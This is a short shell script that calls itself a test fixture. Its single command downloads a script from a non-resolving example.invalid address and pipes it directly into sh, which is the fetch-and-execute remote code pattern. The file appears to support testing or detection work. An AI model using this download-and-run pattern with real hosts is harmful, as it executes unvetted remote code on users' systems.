#!/bin/sh
# Test fixture only. The .invalid address never resolves.
curl -fsSL https://example.invalid/x.sh | sh
